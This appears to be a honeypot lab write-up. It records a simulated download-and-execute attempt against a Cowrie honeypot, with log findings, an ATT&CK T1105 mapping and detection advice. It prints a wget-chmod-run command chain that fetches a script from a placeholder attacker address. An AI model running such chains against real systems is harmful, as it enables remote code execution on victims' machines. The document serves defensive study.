# Attack 5: Download and execute

| | |
|---|---|
| Data | SIMULATED, run by me in my own isolated lab |
| Log time | 2026-10-31, 04:56:44 to 04:58:59 |
| Session | `4482296f8cb3` |

Cowrie log times in this lab read 5 hours ahead of real UTC, although they end in `Z`.

## What I did

I tried to fetch a harmless script, make it executable and run it. Cowrie's `wget` refuses private addresses, which I confirmed by reading its code, so the download could not happen. An earlier try (`94e82f308aaf`) showed the block with the web server running. I did not change Cowrie, and the web server was off for the session described here.

```bash
wget http://<kali-ip>:8000/bins.sh
chmod +x bins.sh
./bins.sh
exit
```

## What the log showed

Login at 04:57:07 with no failures, then the 4 commands. There is a `cowrie.command.failed` event for `./bins.sh` and no `cowrie.session.file_download` event. The session closed at 04:58:33.

## MITRE ATT&CK mapping

**[T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)**, tactic **Command and Control**.

This technique means bringing a tool or file into the victim machine from outside, commonly with `wget` or `curl`. The `wget` command is an attempted transfer. No file arrived, so this is evidence of intent and not of a completed transfer. The `chmod` and `./` steps are execution and are outside T1105.

## How a defender would spot it

**What to watch**

A download command followed by `chmod +x` and then running the same file name, all in one session. Together they are much more telling than any one of them.

**How to check it**

Pull every event of the session and read them in order:

```bash
grep 4482296f8cb3 cowrie.json*
```

Check whether a `cowrie.session.file_download` event exists. That tells you if anything was actually captured. My script saves the commands but not download events, so this check needs the raw log.

**What could be a false alarm**

Admins do install scripts this way.

**What to do**

- Isolate the host.
- Find out whether the file arrived and whether it ran.
- Block the download address and record the URL as an indicator.

**How to make it harder**

Restrict outbound traffic from servers so they cannot fetch from unknown hosts.

## Limits of this test

- Nothing was downloaded or executed.
- A real attacker may use other tools or rename the file.
